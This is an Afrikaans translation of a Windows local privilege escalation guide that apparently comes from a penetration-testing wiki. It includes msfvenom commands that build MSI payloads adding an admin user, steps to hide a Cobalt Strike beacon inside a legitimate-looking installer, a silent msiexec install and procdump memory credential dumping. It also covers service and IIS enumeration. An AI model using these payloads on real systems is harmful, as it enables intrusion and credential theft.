’n **plaaslike voorregte-eskalasie** -kwesbaarheid bestaan in Windows-**domeinomgewings** onder spesifieke omstandighede. Hierdie omstandighede sluit omgewings in waar **LDAP-ondertekening nie afgedwing word nie,** gebruikers selfregte het wat hulle toelaat om **Resource-Based Constrained Delegation (RBCD)** op te stel, en gebruikers die vermoë het om rekenaars binne die domein te skep. Dit is belangrik om daarop te let dat aan hierdie **vereistes** voldoen word met **verstekinstellings**.

’n Plaaslike Kerberos-aflos kan van ’n aanmelding met laer voorregte na ’n bevoorregte skryfbewerking in die gids oorgaan wanneer ’n geskikte COM-bediener staaf en die afgeloste hoofentiteit regte op die teikenobjek het. [KrbRelay dokumenteer](https://github.com/cube0x0/KrbRelay) LDAP-skryfbewerkings vir sowel RBCD as `msDS-KeyCredentialLink` (skadu-geloofsbriewe); KrbRelayUp outomatiseer sommige van hierdie paaie. ’n RBCD-ketting vereis toepaslike delegering en regte op die teikenobjek, terwyl ’n skadu-geloofsbrieweketting skryfrege op sleutelnommers vereis, asook ’n KDC wat die sertifikaatstawingspad ondersteun. Nie een van die paaie volg bloot uit lidmaatskap van die domein nie.

Gaan die werklike DC se beleid vir [LDAP-ondertekening](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) en [LDAPS-kanaalbinding](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) na, die objek-ACL van die afgeloste identiteit, en die stawings- en nabootsingsvlakke van die gekose COM-klas. Die oproeper se aanmeldtipe en geloofskonteks is belangrik: ’n WinRM-sessie kan anders optree as ’n interaktiewe aanmelding of ’n aanmelding met nuwe geloofsbriewe. Firewall-/OXID-roetering en geïnstalleerde opdaterings kan ook die resultaat verander. Beskou ’n permissiewe beleid of ooreenstemmende ACL as iets wat nagegaan moet word; passiewe enumerasie behoort nie COM-dwang, aflosverifikasie of skryfbewerkings na die gids te veroorsaak nie. ’n Skadu-geloofsbrief vir ’n masjienrekening kan tot ’n masjienkaartjie lei en, slegs as daardie rekening die vereiste gidsreplikasieregte het, tot ’n afsonderlike DCSync-roete.

Vind die **uitbuiting in** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Vir meer inligting oor die aanval se vloei, kyk na [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**As** hierdie 2 registersleutels **geaktiveer** is (waarde is **0x1**), kan gebruikers met enige voorreg **installeer** (uitvoer) `*.msi`-lêers as NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Metasploit-loonvragte

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

As jy ’n meterpreter-sessie het, kan jy hierdie tegniek outomatiseer met die module **`exploit/windows/local/always_install_elevated`**

### PowerUP

Gebruik die `Write-UserAddMSI`-opdrag van PowerUp om in die huidige gids ’n Windows MSI-binêre lêer te skep om voorregte te verhoog. Hierdie skrip skryf ’n vooraf saamgestelde MSI-installeerder uit wat ’n versoek vir die byvoeging van ’n gebruiker/groep vertoon (jy sal dus GUI-toegang nodig hê):

```
Write-UserAddMSI
```

Voer die geskepte binêre lêer uit om voorregte te verhoog.

### <span class="translation-source-anchor" id="msi-wrapper"></span>MSI-omhulsel

Lees hierdie tutoriaal om te leer hoe om ’n MSI-omhulsel met hierdie nutsding te skep. Let daarop dat jy ’n “**.bat**”-lêer kan omhul as jy **net** **opdragreëls** wil **uitvoer** .


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Skep ’n MSI met WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Skep ’n MSI met Visual Studio

- **Genereer** met Cobalt Strike of Metasploit ’n **nuwe Windows EXE TCP-loonvrag** in `C:\privesc\beacon.exe`
- Maak **Visual Studio** oop, kies **Create a new project** en tik “installer” in die soekkassie. Kies die **Setup Wizard** -projek en klik **Next**.
- Gee die projek ’n naam, soos **AlwaysPrivesc**, gebruik **`C:\privesc`** as die ligging, kies **plaas oplossing en projek in dieselfde gids** en klik **Skep**.
- Klik herhaaldelik op **Next** totdat jy stap 3 van 4 bereik (kies lêers om in te sluit). Klik op **Add** en kies die Beacon-loonvrag wat jy pas gegenereer het. Klik dan op **Finish**.
- Merk die **AlwaysPrivesc** -projek in die **Solution Explorer** en verander in **Properties** **TargetPlatform** van **x86** na **x64**.
  - Daar is ander eienskappe wat jy kan verander, soos die **Outeur** en **Vervaardiger** , wat die geïnstalleerde toepassing meer wettig kan laat lyk.
- Regskliek op die projek en kies **View > Custom Actions**.
- Regskliek op **Install** en kies **Add Custom Action**.
- Dubbelklik op **Application Folder**, kies jou **beacon.exe** -lêer en klik **OK**. Dit verseker dat die beacon-loonvrag uitgevoer word sodra die installeerder begin word.
- Verander onder **Custom Action Properties** **Run64Bit** na **True**.
- Laastens, **bou dit**.
  - As die waarskuwing `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'` gewys word, maak seker dat jy die platform op x64 stel.

### <span class="translation-source-anchor" id="msi-installation"></span>MSI-installasie

Om die **installasie** van die kwaadwillige `.msi`-lêer in die **agtergrond:** uit te voer

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Om hierdie kwesbaarheid uit te buit, kan jy gebruik: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antivirus en opsporingsprogramme

### <span class="translation-source-anchor" id="audit-settings"></span>Ouditinstellings

Hierdie instellings bepaal wat **aangeteken** word, daarom moet jy daarop let

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows Event Forwarding: dit is nuttig om te weet waarheen die logs gestuur word

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** is ontwerp vir die **bestuur van plaaslike Administrateurwagwoorde**, en verseker dat elke wagwoord **uniek, ewekansig en gereeld opgedateer** word op rekenaars wat aan ’n domein gekoppel is. Hierdie wagwoorde word veilig in Active Directory gestoor en is slegs toeganklik vir gebruikers aan wie voldoende toestemmings deur middel van ACL's toegeken is, sodat hulle plaaslike administrateurwagwoorde kan sien indien hulle gemagtig is.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Indien dit aktief is, word **wagwoorde in gewone teks in LSASS gestoor** (Local Security Authority Subsystem Service).\
[**Meer inligting oor WDigest op hierdie bladsy**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>LSA-beskerming

Vanaf **Windows 8.1** het Microsoft verbeterde beskerming vir die Local Security Authority (LSA) bekendgestel om pogings deur onbetroubare prosesse om **die geheue daarvan te lees** of kode in te spuit, te **blokkeer** , wat die stelsel verder beveilig.\
[**Meer inligting oor LSA-beskerming hier**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Beskerming van aanmeldbewyse

**Credential Guard** is in **Windows 10** bekendgestel. Die doel daarvan is om geloofsbriewe wat op ’n toestel gestoor is, te beskerm teen bedreigings soos pass-the-hash-aanvalle. [**Meer inligting oor Credential Guard is hier beskikbaar.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Gekasde geloofsbriewe

**Domeingeloofsbriewe** word deur die **Local Security Authority** (LSA) geverifieer en deur bedryfstelselkomponente gebruik. Wanneer ’n gebruiker se aanmeldingsdata deur ’n geregistreerde sekuriteitspakket geverifieer word, word domeingeloofsbriewe vir die gebruiker gewoonlik gevestig.\
[**Meer inligting oor gekasde geloofsbriewe hier**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Gebruikers en groepe

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Lys gebruikers en groepe

Jy moet kyk of enige van die groepe waaraan jy behoort interessante toestemmings het

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Bevoorregte groepe

As jy **aan ’n bevoorregte groep behoort, kan jy dalk voorregte eskaleer**. Lees hier meer oor bevoorregte groepe en hoe om dit te misbruik om voorregte te eskaleer:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Tokenmanipulasie

**Lees meer** oor wat ’n **token** is op hierdie bladsy: [**Windows-tokens**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Gaan na die volgende bladsy om **meer te wete te kom oor interessante tokens** en hoe om dit te misbruik:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Aangemelde gebruikers / sessies

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Tuisvouers

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Wagwoordbeleid

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Kry die inhoud van die knipbord

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Prosesse wat loop

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Lêer- en vouertoestemmings

Om mee te begin, lys die prosesse en **kyk vir wagwoorde in die opdragreël van die proses**.\
Kyk of jy **’n lopende binêre lêer kan oorskryf** of skryftoestemmings op die binêre lêer se vouer het om moontlike [**DLL-kapingaanvalle**](dll-hijacking/index.html) uit te buit:

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Kyk altyd of daar moontlik [**electron/cef/chromium-ontfouters** loop; jy kan dit dalk misbruik om voorregte te eskaleer](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

’n Ontfouterluisteraar kan van korte duur wees; daarom bewys die afwesigheid daarvan in ’n enkele passiewe poortopname nie dat dit nooit blootgestel was nie. Bring enige waargenome luisteraar in verband met sy PID, die proseseienaar en die laerbevoorregte gebruiker se vermoë om dit te bereik; ’n toepassing se naam of ontfoutingsvlag alleen bewys nie dat kode tussen gebruikers uitgevoer kan word nie. Hou roetine-enumerasie passief eerder as om ontfouteropdragte te stuur.

**Kontroleer toestemmings vir die prosesse se binêre lêers**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Kontroleer toestemmings vir die vouers van die prosesse se binaries (**[**DLL-kaping**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Snort-dinamiese voorverwerker-gidse

Snort 2 kan gedeelde biblioteke laai vanaf ’n `dynamicpreprocessor directory` wat verklaar is in die konfigurasie wat met `snort.exe -c <config>` gekies is. Vir ’n geskeduleerde taak of diens wat Snort onder ’n ander rekening laat loop, ondersoek daardie spesifieke konfigurasie en die ACL van die verklaarde modulegids. As jou token lêers daar kan skep, is die pad ’n kandidaat vir ondersoek na kode-uitvoering wanneer daardie taak of diens volgende modules laai. Verifieer die effektiewe voorregte van die rekening waaronder dit loop, die aktiewe konfigurasie, moduleversoenbaarheid en enige weierings- of deelbeperkings; ’n skryfbare gids op sigself bewys nie voorregte-eskalasie nie. [Snort se dokumentasie oor dinamiese voorverwerkers](https://www.snort.org/documents/dpx-readme) beskryf die laai van modules tydens looptyd.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Bevoorregte webdiens met ’n skryfbare dokumentwortel

Vergelyk op ’n Windows Apache-installasie die diens se uitvoerbare pad en rekening waaronder dit loop met die `DocumentRoot` in die aktiewe `httpd.conf`. Vir ’n konvensionele XAMPP-uitleg, ondersoek `C:\xampp\apache\conf\httpd.conf` en die ACL van die gekonfigureerde dokumentwortel, dikwels `C:\xampp\htdocs`. As ’n gebruiker met laer voorregte lêers in daardie wortel kan skep terwyl Apache as `LocalSystem` loop, kan kode-uitvoering aan die bedienerkant die gasheer se voorreggrens oorsteek. Bevestig dat die diens loop, dat die presiese pad bedien word en dat ’n bedienerkant-hanteerder die lêertipe verwerk; ’n skryfbare wortel bewys op sigself slegs dat lêers geskep kan word. Ondersoek ACL’s sonder om ’n toetsskriflêer te skryf:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

Vir ’n konvensionele WAMP-installasie kan die diens na ’n weergawebenoemde `C:\wamp64\bin\apache\apache*\bin\httpd.exe` wys (of `C:\wamp\...` vir ’n 32-bis-uitleg), met die konfigurasie langsaan onder `conf\httpd.conf` en ’n verstekwortel van `C:\wamp64\www` of `C:\wamp\www`. Kontroleer saam die presiese diensbeeld, die identiteit waaronder dit loop, die effektiewe `DocumentRoot` (insluitend die uitbreiding van `${INSTALL_DIR}` en virtuele-gasheer-oorheersings) en die wortel se ACL. ’n Skryfbare WAMP-gids bewys nie dat Apache as `SYSTEM` loop of die ingediende lêer uitvoer nie. [Apache dokumenteer hoe ’n Windows-diens sy konfigurasie kies](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Skryfbare IIS-wortel en toepassingspoel se netwerkidentiteit

Koppel vir IIS ’n skryfbare fisiese gids aan ’n **aktiewe webwerf/toepassing** in `applicationHost.config`, en identifiseer dan die gekonfigureerde poel en bedienerkant-hanteerder. Kode wat in ’n bediende gids geplaas word, loop slegs as die poel indien IIS daardie lêertipe verwerk en die roete bereikbaar is. Kontroleer die huidige gebruiker se effektiewe toegang om lêers te skep, die webwerf se looptydstatus, die hanteerder en padspesifieke oorheersings voordat ’n skryfbare gids as kode-uitvoering beskou word.

ASP.NET se dinamiese samestelling bied ’n aparte pad om te ondersoek: gegenereerde lêers in die toepassing se samestellingsgids. Die verstek is ’n `Temporary ASP.NET Files`-gids onder die betrokke .NET Framework-installasie, maar die toepassing se `<compilation tempDirectory>` kan dit verander. [Microsoft dokumenteer die ligging en subgidse per toepassing](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) en [beveel aan dat samestellingsgidse geïsoleer word wanneer toepassingspoele mekaar nie vertrou nie](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). As ’n token met laer voorregte gegenereerde bronkode in die kasgeheue van die **spesifieke** toepassing kan verander, bepaal of daardie toepassing dit hervertaal onder ’n meer bevoorregte [werkerproses-identiteit](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). ’n Lêer- of gids-ACL alleen bewys nie kode-uitvoering nie: korreleer die kasgeheue met die aktiewe toepassing, effektiewe token en ACL, samestellingsinstellings, prosesidentiteit en tydstip van enige hervertaling. Gebruik slegs-lees-metadata-inspeksie; moenie tydens enumerasie samestelling aktiveer of kaslêers verander nie.

’n IIS-poel wat as `ApplicationPoolIdentity` of `NetworkService` opgestel is, staaf gewoonlik teen domeinhulpbronne as die **gasheerrekenaarrekening**, hoewel sy plaaslike token moontlik lae voorregte het. `LocalSystem` het reeds hoë voorregte plaaslik en gebruik ook die rekenaarrekening op die netwerk; `LocalService` bied gewoonlik anonieme netwerkbewyse aan. ’n `SpecificUser`-poel gebruik eerder die rekening wat daarvoor opgestel is. [Microsoft dokumenteer hierdie identiteitstipes](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) en [die netwerkidentiteit van die toepassingspoel](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). ’n weggelate identiteitsinstelling kan die verstekwaardes van die poel erf, wat tussen IIS-weergawes verskil; bepaal dus die effektiewe konfigurasie in plaas daarvan om op grond van die poelnaam te raai. As kode-uitvoering ’n poel met ’n rekenaarrekening-netwerkidentiteit bereik, beoordeel daardie **spesifieke rekenaar se** gidsregte. [DCSync](../active-directory-methodology/dcsync.md) vereis repliseringsregte op die domeinnaamkonteks; ’n masjienrekeningkaartjie of gasheerrol alleen bewys dit nie. Passiewe enumerasie moet die konfigurasie en ACL’s ondersoek sonder om ’n lêer op te laai, netwerkstawing te doen of kaartjies aan te vra.

Vir ’n leesbare ASP.NET-hanteerder wat ’n hulpproses begin, volg enige versoekafgeleide waarde deur stawing, dekripsie, validering en opdragopbou. ’n Hanteerder wat ’n gedekodeerde token aaneenvoeg in `ProcessStartInfo("cmd", "/c ...")`, kan dopmeta-tekens toelaat om die opdrag te verander; [Microsoft dokumenteer `cmd` se spesiale tekens](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Stel vas dat ’n onbetroubare aanroeper die gedekodeerde waarde werklik kan beïnvloed en die hanteerder kan bereik; bepaal dan die effektiewe toepassingspoel- of nagebootste identiteit, asook die kindproses se identiteit. ’n Leesbare bronreël, ’n localhost-luisteraar of ’n swakheid in die tokenformaat alleen bewys nie bevoorregte opdraguitvoering nie. Ondersoek die bronkode en poelkonfigurasie sonder om vervalste versoeke te stuur of die hulpproses tydens passiewe enumerasie uit te voer.

Vir ’n PHP-diens op Windows kan ’n versoekbeheerde pad wat aan [`include` of `require`](https://www.php.net/manual/en/function.include.php) deurgegee word, ’n PHP-lêer wat deur ’n gebruiker met laer voorregte geskryf kan word, onder die werker se identiteit uitvoer. Bevestig dat die versoek daardie stelling kan bereik, die opgeloste pad na ’n lêer verwys wat die gebruiker met laer voorregte kan wysig en die werker kan lees, toepaslike PHP-padbeperkings die insluiting toelaat, en die werker werklik met hoër voorregte loop. ’n Teruglus-luisteraar of ’n skryfbare lêer alleen bevestig nie hierdie ketting nie; ondersoek die bronkode, diensidentiteit en lêer-ACL’s sonder om die eindpunt tydens passiewe enumerasie aan te roep.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Wagwoordontginning uit geheue

Jy kan ’n geheuestorting van ’n lopende proses met **procdump** van Sysinternals maak. Dienste soos FTP het die **bewyse in gewone teks in die geheue**; probeer om die geheue te stort en die bewyse te lees.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Onveilige GUI-toepassings

**Toepassings wat as SYSTEM loop, kan ’n gebruiker moontlik toelaat om ’n CMD te begin of deur gidse te blaai.**

Voorbeeld: "Windows Help and Support" (Windows + F1), soek vir "command prompt", klik op "Click to open Command Prompt"

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Invoer van projeklêers met verhoogde regte

’n Toepassing wat projekte outomaties vanaf ’n aflaaigids skepbaar deur ’n laer gebruiker oopmaak, kruis ’n vertrouensgrens vir invoer onder die invoerder se rekening. Gaan die **presiese skryfbare pad**, die proses of taak wat dit oopmaak, sy effektiewe identiteit en die ontlederbou na. ’n [historiese Ghidra-projekopenings-/herstelkwessie](https://github.com/NationalSecurityAgency/ghidra/issues/71) het XML-eksterne entiteite in projekmetadata toegelaat; ’n netwerkentiteit op Windows kon verifikasie vanaf die invoerrekening veroorsaak indien [uitgaande SMB- en NTLM-beleid](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) dit toelaat. Dit is ’n leidraad vir blootstelling van aanmeldbewyse, nie onmiddellike administrateurtoegang nie: die reaksie moet bruikbaar wees via ’n afsonderlike gemagtigde of kwesbare pad, en huidige bouwe moet teen hul werklike regstellingstatus beoordeel word. Moenie ’n aangepaste projek tydens passiewe enumerasie oopmaak nie; ondersoek die invoerwerkvloei en ACL’s.

## <span class="translation-source-anchor" id="services"></span>Dienste

Die [`SC_MANAGER_CREATE_SERVICE`-reg van die Service Control Manager- (SCM-)objek](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) is afsonderlik van regte op ’n bestaande diens. ’n Suksesvolle leesalleen-[`OpenSCManager`-toegangsversoek](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) vir daardie reg is ’n leidraad vir ondersoek, nie bewys dat ’n nuwe diens kan loop nie. [`CreateService` gee ’n handvatsel terug](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew) met die dienstoegang wat tydens skepping aangevra is; om die diens later weer oop te maak, voer ’n afsonderlike toegangskontrole uit en kan misluk selfs wanneer die oorspronklike handvatsel gebruik kon word. Verifieer afsonderlik die effektiewe plaaslike of afgeleë token, die toegelate handvatselregte, die diensrekening, die beginbeleid en die uitvoerbare lêer se pad. Moenie ’n diens skep of begin tydens passiewe enumerasie nie.

Vir ’n afgeleë diensinstallasiepad, koppel daardie SCM-regte aan ’n deel op die teiken waarna dieselfde **netwerkaanmelding** kan skryf, die onderliggende NTFS-ACL en ’n plaaslike uitvoerbare pad wat die diensrekening kan uitvoer. ’n Rekening sonder administrateurregte kan hierdie grens oorsteek as buitengewoon ruim SCM-regte en die lêerplasingspad albei bestaan; ’n administratiewe deel is nie vanself ’n voorvereiste nie. Skryftoegang tot ’n deel alleen, of ’n SCM-leidraad vir die skep van ’n diens alleen, bewys nie dat die nuwe diens onder ’n hoër identiteit kan begin nie.

’n Bestaande diens kan ’n hulpprogram tydens opstart, afskakeling of ’n ander lewensiklusgebeurtenis aanroep, selfs wanneer dié hulpprogram nie in sy `ImagePath` voorkom nie. As die hulpnaam na ’n gids skryfbaar deur ’n laer gebruiker opgelos word en die diens onder ’n hoër identiteit loop, is ’n ontbrekende hulplêer ’n moontlike vervangingskandidaat, mits die voorwaardes geld. Bevestig die **werklike dienskode of gedokumenteerde helper-aanroep**, die opgeloste uitvoerbare pad en soekvolgorde, regte om gidse te skep, die diensidentiteit en ’n beskikbare lewensiklus-sneller. ’n Skryfbare diensgids of ’n ontbrekende lêer alleen bewys nie dat die diens die lêer laai nie; passiewe ondersoek behoort nie die diens te begin of te stop nie.

Vir ’n bestaande diens [`SERVICE_START` laat toe dat argumente aan `StartService` verskaf word](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); dit verskil van [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights). Gaan die diens se kode of gedokumenteerde koppelvlak na voordat jy starttoegang as meer as ’n beheersreg beskou. As dit ’n argument wat deur die oproeper gekies word as ’n log- of uitvoerpad gebruik, bevestig die diensidentiteit, die presiese vloei van argument na skryfbewerking, padbeperkings en die toestemmings op die **geskepte lêer**. ’n Skryfbewerking na ’n beskermde gids kan slegs tot ’n voorregverhoging lei as daar ’n afsonderlike bevoorregte verbruiker of laaier is wat daardie lêer aanvaar; ’n skryfbare log of startreg op sigself is onvoldoende. Passiewe inventarisering behoort nie die diens te begin of ’n toetslêer te skep nie.

Vir ’n NSClient++-moniteringsagent is ’n leesbare `nsclient.ini` ’n **leidraad vir konfigurasienasien**: dit kan webbewyse bevat, terwyl `boot.ini` die konfigurasie na ’n ander plek kan herlei. Gaan die werklike diensrekening, WEB-luisteraar en toegangsbeleid na, asook of die geverifieerde rol instellings of skrifte kan verander. Bevoorregte uitvoering vereis boonop `CheckExternalScripts` (of ’n ander geaktiveerde uitvoeringspad), ’n geldige reg om ’n opdrag te registreer of te wysig, en ’n sneller wat dit onder die diensidentiteit laat loop. ’n Luisteraar wat slegs op die teruglus-koppelvlak luister, kan steeds vir ’n plaaslike gebruiker bereikbaar wees, maar die lêerpad, wagwoord of luisteraar alleen bewys nie daardie regte nie. Gaan metadata en toestemmings na sonder om geheime te vertoon of die web-API tydens passiewe enumerering aan te roep. Sien die [NSClient++-lêeruitleg](https://nsclient.org/docs/concepts/file-layout/), [riglyne vir web- en skrifsekuriteit](https://nsclient.org/docs/setup/securing/) en [konfigurasie van eksterne skrifte](https://nsclient.org/docs/reference/check/CheckExternalScripts/).

Vir ’n diens waarvan `ImagePath` `nssm.exe` is, ondersoek die werklike uitvoer-as-rekening van die diens en sy `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application` waarde: [NSSM stoor die kindtoepassing daar](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h), terwyl `AppDirectory` die gekonfigureerde werkgids daarvan is. Gaan die kinduitvoerbare lêer en die ACL’s van sy ouergidse na voordat jy die toestemmings van die omhulsel as die volledige diensgrens beskou. ’n Plaaslike WCF- of SOAP-eindpunt wat deur daardie kind blootgestel word, is ’n afsonderlike leidraad vir ondersoek: bevestig dat die eindpunt vir die gebruiker met minder voorregte bereikbaar is, dat die presiese bewerking hul invoer aanvaar, en dat die dienskind die onveilige bewerking onder ’n hoër identiteit uitvoer. Die diensrekening, ’n eindpunt-URL of ’n skryfbare pad alleen bewys nie voorregverhoging nie; moenie diensbewerkings tydens passiewe enumerering aanroep nie.

Volg vir ’n pasgemaakte WCF-bewerking ’n string wat deur die oproeper beheer word tot in enige PowerShell-runspace. [`Pipeline.Commands.AddScript` voeg skrifteks by](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), en [`Pipeline.Invoke` voer die pyplyn uit](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). ’n [`netTcpBinding` met Windows-vervoerbewyse](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) staaf die kliënt, maar magtiging om daardie **spesifieke** bewerking aan te roep en die runspace se effektiewe identiteit moet afsonderlik nagegaan word. ’n Pad vanaf invoer van ’n oproeper met minder voorregte na `AddScript` onder ’n hoër diensidentiteit vorm ’n kode-uitvoeringsgrens; ’n luisterpoort, geverifieerde kliënt of ongebruikte metode in ’n onverwante samestelling is op sigself nie bewys nie. Gaan die ontplooide diens, kontrak, magtiging en nabootsingsinstellings staties na sonder om die eindpunt tydens enumerering aan te roep.

Dienssnellers laat Windows ’n diens begin wanneer sekere toestande voorkom (aktiwiteit op ’n benoemde pyp/RPC-eindpunt, ETW-gebeure, IP-beskikbaarheid, toestelverbinding, GPO-verversing, ens.). Selfs sonder SERVICE_START-regte kan jy dikwels bevoorregte dienste begin deur hul snellers te aktiveer. Sien hier tegnieke vir enumerering en aktivering:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Visual Studio-diagnostiese versameldiens

Visual Studio-installasies met C/C++-nutsmiddels kan `VSStandardCollectorService150` insluit, ’n diagnostiese diens wat ingestel is om as `LocalSystem` te loop. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/) het ’n koppelingspunt- en objekbestuurder-skakel-resiesaanval gebruik om ’n diens se DACL-terugstelling te herlei. Die gedemonstreerde eskalasie het ook ’n bruikbare MSI-herstelpad vir die Visual Studio Setup WMI Provider en die teiken daarvan `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe` vereis. Die komponent is in Januarie 2024 reggestel.

Vir passiewe triage, inspekteer die rekening en binêre pad van daardie enkele diens, kyk of die Setup WMI-samestellerpad bestaan, en bevestig die pleisterstatus van die geïnstalleerde komponent. ’n Diensinskrywing, Visual Studio-produkweergawe of samestellerlêer alleen bewys nie dat die gasheer kwesbaar is nie. Inspeksie hoef nie die diens te begin of ’n herstel uit te voer nie.

Kry ’n lys van dienste:

```bash
net start
wmic service list brief
sc query
